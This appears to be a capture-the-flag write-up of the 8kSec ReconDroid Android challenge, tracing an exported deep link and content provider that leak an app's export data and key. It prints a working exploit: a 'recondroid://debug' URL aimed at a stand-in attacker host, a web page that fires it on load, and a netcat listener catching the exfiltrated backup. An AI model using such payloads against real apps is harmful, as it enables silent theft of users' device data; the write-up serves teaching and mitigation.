---
title: "ReconDroid — 8kSec (The Application Intelligence Provider)"
published: 2026-08-09
description: "A full walkthrough of the 8kSec ReconDroid challenge: a single web page that makes the app silently export its application-intelligence backup — and its export key — to our server, using no permission the app does not already hold."
image: "/img/certs/8ksec/cert-recondroid-1.png"
tags: [android, 8ksec, mobile-hacking-lab, deep-link, content-provider, exported-components, exfiltration, reverse-engineering]
category: "mobile"
draft: false
---

## The challenge

ReconDroid is pitched as *The Application Intelligence Provider* — an app that inventories what is installed on the device, gathers some system information, and can "export" that intelligence as a backup, protected by a key it manages internally. The target package is `com.eightksec.recondroid`.

The goal 8kSec sets is specific and, honestly, a little mean: build a **web page** that, when the victim opens it in their Android browser, makes ReconDroid run its export and send the result to a server we control — **without requesting any permission beyond those the app already has**. No shell on the device, no extra grants, no "install this other app." Just a link.

The tools we will use are the usual, comfortable set: **jadx / jadx-gui** and **apkanalyzer** for the static work, **adb** to install and observe, and a browser plus a tiny HTTP server and **netcat** to catch the data.

## Installing and watching it run

We start the way we always should — by using the app the way a normal user would, before touching a decompiler:

```bash
adb install -r ReconDroid.apk
```

Opening it, the app enumerates the installed applications and some device/system details, and it talks about an *export* protected by a *key* it generates and stores. Poking around the filesystem, the export/backup material lands under the app's own external directory:

```text
/sdcard/Android/data/com.eightksec.recondroid/
```

Two things are already interesting. First, the app is clearly willing to package up a meaningful amount of information about the device. Second, there is a *key* in the middle of this — so if we can both trigger the export **and** learn the key, we get the data in a form we can actually read.

## Decompiling

Let's inspect the source with **jadx**:

```bash
jadx -d recondroid_src ReconDroid.apk
# or, for a graphical review:
jadx-gui ReconDroid.apk
```

And read the manifest on its own, because in a challenge like this the manifest usually tells you where the door is:

```bash
apkanalyzer manifest print ReconDroid.apk
```

What we are hunting for is the standard check-list: exported activities, `VIEW` / `BROWSABLE` intent filters (those are the ones a web page can reach), any custom URI scheme, and anything that smells like *debug*, *export*, *backup*, or *key*.

## The manifest — an open front door

The manifest gives us exactly that. `MainActivity` is **exported**, and alongside its normal launcher filter it registers a **browsable** custom scheme:

```xml
<activity android:name=".MainActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.MAIN"/>
    <category android:name="android.intent.category.LAUNCHER"/>
  </intent-filter>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="recondroid"/>
  </intent-filter>
</activity>
```

The `BROWSABLE` category is the important word. It means a link of the form `recondroid://…` is something the Android browser is allowed to hand straight to this activity — no other app, no prompt, just a navigation. That is our entry point.

There is also a content provider declared for "debug" data, which we will come back to:

```xml
<provider
  android:name=".DebugInfoProvider"
  android:authorities="com.eightksec.recondroid.debug"
  android:exported="true"/>
```

## Following the link inside MainActivity

Back in `MainActivity`, the deep link is parsed when the activity receives the `VIEW` intent (through `onCreate` / `onNewIntent`). The code reads the URI's host/path and routes it — the two branches that matter are the **export** handler and the **debug** handler:

```java
// simplified from the decompiled MainActivity
Uri data = getIntent().getData();
if (data != null && "recondroid".equals(data.getScheme())) {
    String route = data.getHost();           // e.g. "debug" or "export"
    if ("debug".equals(route)) {
        handleDebugDeeplink(data);
    } else if ("export".equals(route)) {
        handleExportDeeplink(data);
    }
}
```

Reading `handleDebugDeeplink()`, the shape of the problem appears. It pulls parameters straight out of the URI — an `action`, and a `host` and `port` for where to send things — and then calls the app's own export routine:

```java
void handleDebugDeeplink(Uri data) {
    String action = data.getQueryParameter("action");   // e.g. get_key
    String host   = data.getQueryParameter("host");      // attacker IP
    String port   = data.getQueryParameter("port");      // attacker port
    String key    = data.getQueryParameter("key");       // optional
    if (key == null) {
        key = SecureKeyManager.getCurrentKey(this);      // auto-filled, unvalidated
    }
    performAutoExport(host, port, key, action);          // no auth, no confirmation
}
```

There is no authentication, no user confirmation, and no validation of *where* the data is going — `host` and `port` come entirely from the URL we control. And the small detail that turns this from "interesting" into "game over": when the `key` parameter is **missing**, the handler quietly fills it in with the app's **current** key via `SecureKeyManager`. We do not even need to know the key; the app attaches it for us.

## SecureKeyManager and why the key matters

`SecureKeyManager` is the class that generates and stores the export key (in `SharedPreferences`). The export is encrypted/authenticated with it, so on its own an exported blob would be opaque. But because `handleDebugDeeplink()` auto-fills the current key into the export when we omit it, the data we receive is already tied to the key the app is using — and, as we are about to see, that key is also readable directly.

## The exposed content provider

Remember the `DebugInfoProvider` from the manifest — `exported="true"`, with no read permission. It surfaces the app's `SharedPreferences` (configuration and the export key) over a fixed, predictable URI:

```text
content://com.eightksec.recondroid.debug/debug_info
```

Any app on the device can query it with no permission:

```java
Cursor c = getContentResolver().query(
    Uri.parse("content://com.eightksec.recondroid.debug/debug_info"),
    null, null, null, null);
```

So there are really two leaks working together: the deep link exfiltrates the **data** (and attaches the key for us), and the provider leaks the **key** itself to any local app for offline decryption or further pivoting. For the web-only challenge we lean on the deep link; the provider is the reason the exported data is ultimately readable rather than just a sealed box.

## The vulnerability, stated plainly

- `MainActivity` is exported with a **`BROWSABLE`** `recondroid://` scheme, so a web page can reach it.
- `handleDebugDeeplink()` → `performAutoExport()` runs with **no validation and no user interaction**, and takes the destination `host`/`port` from the URL.
- A **missing `key`** is auto-filled with the app's current key, so the export we trigger is bound to the real key.
- `DebugInfoProvider` is exported with no permission and hands out the key over a fixed URI.

None of this needs a permission we do not already have — which is exactly what the challenge asked us to prove.

## Building the exploit

The payload is just a URL. The `debug` route, asking for the key action, pointed at our listener:

```text
recondroid://debug?action=get_key&host=<ATTACKER_IP>&port=7777
```

We wrap it in a minimal page that navigates to the link the moment it loads, with a visible link as a fallback for stricter browsers:

```html
<!doctype html>
<html>
  <head><meta charset="utf-8"><title>Loading…</title></head>
  <body>
    <a id="go" href="recondroid://debug?action=get_key&host=ATTACKER_IP&port=7777">
      Continue
    </a>
    <script>
      // fire the deep link automatically
      location.href = "recondroid://debug?action=get_key&host=ATTACKER_IP&port=7777";
    </script>
  </body>
</html>
```

On our side we stand up two things — a listener to catch what the app sends, and a web server to host the page:

```bash
# catch the exported data (loop so each run is captured)
while true; do nc -lnvp 7777 > recon.txt; echo "---- received ----"; done

# host the exploit page
python3 -m http.server 8000
```

## Capturing the data

The victim opens our page in their Android browser. The browser sees the `recondroid://` navigation, recognises the registered `BROWSABLE` scheme, and hands the intent to `MainActivity`. `handleDebugDeeplink()` runs, auto-fills the key, and `performAutoExport()` POSTs the backup to `ATTACKER_IP:7777`. There is **no prompt and no extra permission** — the only "interaction" is opening a link.

What lands in `recon.txt` is the export itself: an HTTP `POST` carrying a multipart form-data body with the backup file — the installed-application inventory, the collected system information, UIDs and install dates, and the export key that the handler attached for us. From there the data is fully readable; if we ever needed the key independently, the content provider at `content://com.eightksec.recondroid.debug/debug_info` hands it over as well.

## Mitigations

- **Do not expose sensitive operations through a `BROWSABLE` deep link.** An export like this should require an explicit, authenticated action inside the app, not an intent anyone can send.
- **Never take the destination from the URI.** Validate and allow-list where an export may go; a `host`/`port` straight out of a link is an open redirect for data.
- **Do not auto-fill the key.** Silently substituting the current key when the parameter is missing removes the one thing that might have slowed an attacker down.
- **Lock down the content provider.** `DebugInfoProvider` should be `exported="false"` (or guarded by a signature-level permission) and should never surface the key through `SharedPreferences`.
- **Require user confirmation** that an external intent cannot drive, so an export can never happen silently from a web page.
